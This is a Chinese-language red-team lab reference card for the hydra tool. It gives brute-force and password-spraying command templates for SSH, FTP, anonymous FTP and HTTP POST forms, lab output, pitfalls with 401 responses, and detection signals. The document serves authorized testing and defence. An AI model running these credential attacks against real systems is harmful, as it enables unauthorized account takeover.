# hydra 多协议口令测试（R-TOOL-03）

- 适用系统与版本：Linux；实测 hydra 9.7（Kali Rolling 2026.3，WSL2）。
- 占位符：`<HOST>`、`<PORT>`、`<USER>`、`<USERS>`、`<PASSWORDS>`、`<PASSWORD>`、`<PATH>`。
- 证据状态：靶场实测（`work/redteam/lab-20261230/raw/run3.txt`、`run3b.txt`、`run3c.txt`）。

## SSH / FTP

```bash
# -l 单用户 -P 口令表 -s 端口 -t 并发 -f 首个命中即停 -I 忽略 restore 文件
hydra -l <USER> -P <PASSWORDS> -s <PORT> -t 4 -f -I ssh://<HOST>
# 多用户 + 单口令
hydra -L <USERS> -p <PASSWORD> -s <PORT> -t 4 -f -I ssh://<HOST>
# FTP
hydra -l <USER> -P <PASSWORDS> -s <PORT> -t 4 -f -I ftp://<HOST>
# 匿名 FTP（-e n 试空口令）
hydra -l anonymous -e n -s <PORT> -t 1 -I ftp://<HOST>
```

实测（`run3.txt` 11、22、31 行，`run3b.txt` 36 行）：`[2222][ssh] host: 127.0.0.1   misc: (null)   login: labuser   password: <PASSWORD>`、`[2121][ftp] ... login: anonymous`。

## http-post-form 与 401 陷阱

```bash
# 表单路径:字段=^USER^&字段=^PASS^:失败判据；F= 失败特征串，S= 成功特征串
hydra -l <USER> -P <PASSWORDS> -s <PORT> -t 4 -f -I \
  http-post-form "<PATH>:username=^USER^&password=^PASS^:F=INVALID"
```

实测结论：

- 登录页失败返回 **401** 时，hydra 每试一次都报 `[ERROR] received HTTP error code 401. The target may be using HTTP auth, not a web form.  Use module "http-get" instead, or set "1=".`（`run3.txt` 41–42 行）但最终仍能打出命中（`run3.txt` 43 行），随后写 `./hydra.restore`（`run3b.txt` 13 行）。下一分支：先看登录接口失败状态码，200 就用 `F=`/`S=` 判据（`run3c.txt` 6–9 行 `F=INVALID`、17–20 行 `S=WELCOME` 均成功）。
- 路径不存在时：`1 of 1 target completed, 0 valid password found`（`run3c.txt` 22–28 行），不会报错。
- `hydra -U ssh` 输出 `The Module ssh does not need or support optional parameters`（`run3b.txt` 40–47 行）；不支持可选参数的模块直接写协议 URL。
- SMB 目标无 445 端口：`[ERROR] could not connect to target smb://127.0.0.1:445/`，rc=0（`run3b.txt` 48–55 行）。

## 对应检测观测

- 401/200 每一次尝试都对应一次 HTTP 请求，可在访问日志按时间窗与 UA 聚类；hydra 默认 UA 可在请求头识别。
- 认证失败事件（4625/sshd 日志）的模式与 medusa 相同，区别在并发与目标端口。

## 来源与许可

- hydra 9.7（van Hauser/THC），AGPL-3.0；原始输出 `work/redteam/lab-20261230/raw/run3*.txt`。
